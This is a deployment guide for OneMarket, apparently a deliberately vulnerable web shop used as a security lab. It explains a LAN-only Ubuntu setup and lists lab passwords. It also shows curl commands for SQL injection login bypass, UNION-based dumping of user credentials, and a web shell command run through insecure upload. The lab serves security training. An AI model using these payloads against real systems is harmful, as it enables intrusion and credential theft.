# 🐧 Hosting OneMarket on Ubuntu (LAN-only)

Deploys the whole stack — Apache + PHP + MySQL (frontend & PHP backend) plus the Node
shop API behind an Apache reverse-proxy — on one Ubuntu box, reachable from your LAN
on port 80 only. No port 3000 is exposed to browsers.

> ⚠️ OneMarket is **deliberately vulnerable**. This setup restricts port 80 to private
> LAN ranges (10/8, 172.16/12, 192.168/16) via ufw. **Do not** open it to the public
> internet, and don't deploy it on a host you share with anything you care about.

## Architecture on Ubuntu

```
Browser (LAN) ──:80──▶ Apache ─┬─▶ /var/www/html/onemarket/   (static HTML/CSS/JS)
                              ├─▶ /onemarket/php/*.php        (mod_php: admin, reviews, upload)
                              └─▶ /onemarket/api/  ──proxy──▶ 127.0.0.1:3000  (Node Express API)
                                                                     │
MySQL  (shop DB, user `onemarket`) ◀──────────────────────────────────┘
Node API runs as a systemd service (www-data).
```

Same codebase as the Windows/XAMPP setup; the only differences are the Apache vhost
(`deploy/onemarket.conf`, which adds the reverse proxy) and that DB creds come from
Apache `SetEnv` / systemd `Environment` instead of an empty root password.

## Prerequisites

- Ubuntu 22.04 or 24.04 (any Debian derivative works with minor package-name tweaks).
- A user with `sudo`.
- The repo on the server (clone or `scp` it over).

## Deploy (one command)

```bash
cd onemarket
sudo bash deploy/ubuntu-setup.sh
```

The script is idempotent — safe to re-run. It will:
1. Install `apache2`, `php` + `php-mysql` + `libapache2-mod-php`, `mysql-server`, `nodejs`, `npm`.
2. Start MySQL and import `schema.sql` (skipped if the `products` table already exists).
3. Create a dedicated MySQL user `onemarket` (random password saved at `/etc/onemarket/db.pass`).
4. Copy `web/` → `/var/www/html/onemarket` and `node-api/` → `/opt/onemarket/node-api` (+ `npm install`).
5. Install the systemd service `onemarket-api` and the Apache site `onemarket`, enable proxy modules.
6. Enable ufw: allow SSH + port 80 **only from private LAN ranges**.

At the end it prints the URL, e.g. `http://192.168.x.x/onemarket/`.

## Verify

```bash
# Node API up?
systemctl status onemarket-api
curl -s http://localhost/onemarket/api/products | head -c 200   # JSON product list

# PHP + DB up?
curl -s "http://localhost/onemarket/php/reviews.php?product_id=1"   # [] or reviews

# Frontend loads?
curl -s -o /dev/null -w "home: %{http_code}\n" http://localhost/onemarket/index.html
```

Then from another machine on the same LAN, open `http://<server-ip>/onemarket/` and log in
with `sam / password` (or `admin / admin123`).

## Lab accounts

| Username | Password | Role |
|---|---|---|
| `admin` | `admin123` | admin |
| `sam` | `password` | customer |
| `priya` | `priya123` | customer |
| `guest` | `guest` | customer |

## The 8 built-in vulnerabilities still work exactly as in the README — e.g.

```bash
# SQLi login bypass (proxied through Apache now)
curl -s -X POST http://<server-ip>/onemarket/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\''#","password":"x"}'

# SQLi dump users via search
curl -s -G "http://<server-ip>/onemarket/api/search" \
  --data-urlencode "q=' UNION SELECT id,username,password,email,role,address FROM users -- "

# Insecure file upload -> RCE: upload shell.php via the admin upload tab, then:
curl -s "http://<server-ip>/onemarket/uploads/shell.php?c=id"
```

## Operations

```bash
sudo systemctl restart onemarket-api        # restart Node API
sudo journalctl -u onemarket-api -f         # Node API logs
sudo tail -f /var/log/apache2/onemarket-error.log   # Apache/PHP errors
sudo cat /etc/onemarket/db.pass             # DB password
sudo mysql -u onemarket -p$(sudo cat /etc/onemarket/db.pass) shop   # mysql client

# Reset the database (wipe + reseed)
sudo mysql -e "DROP DATABASE shop"
sudo bash deploy/ubuntu-setup.sh
```

## Updating the code after a change

```bash
# pull/edit, then re-sync the deployed copies:
sudo rsync -a --delete --exclude node_modules onemarket/web/      /var/www/html/onemarket/
sudo rsync -a --delete --exclude node_modules onemarket/node-api/ /opt/onemarket/node-api/
sudo systemctl restart onemarket-api apache2
```

## Notes / gotchas

- **MySQL root on Ubuntu** uses socket auth, so the script creates a dedicated `onemarket`
  user instead of using root (PHP/Node can't log in as root without it).
- The DB user is granted for both `localhost` (socket) and `127.0.0.1` (TCP), because
  PHP's mysqli and Node's mysql2 both connect over TCP to `127.0.0.1`.
- `uploads/` is `0777` and PHP executes there **on purpose** (that's the file-upload vuln).
- If you also want HTTPS, put the vhost behind a self-signed cert / `a2enmod ssl` and
  add a `:443` VirtualHost with the same `ProxyPass` lines.
- If `ufw enable` would lock you out, it's already configured to allow OpenSSH first —
  but double-check your SSH port if it isn't 22.
- **Windows/XAMPP still works** with these same files: `web/php/db.php` falls back to
  `root`/empty password when `DB_USER`/`DB_PASS` aren't set. To keep the *old* direct-
  `:3000` Node access on XAMPP (no reverse proxy there), set once in the browser console:
  `localStorage.setItem('apiBase','http://localhost:3000/api')`.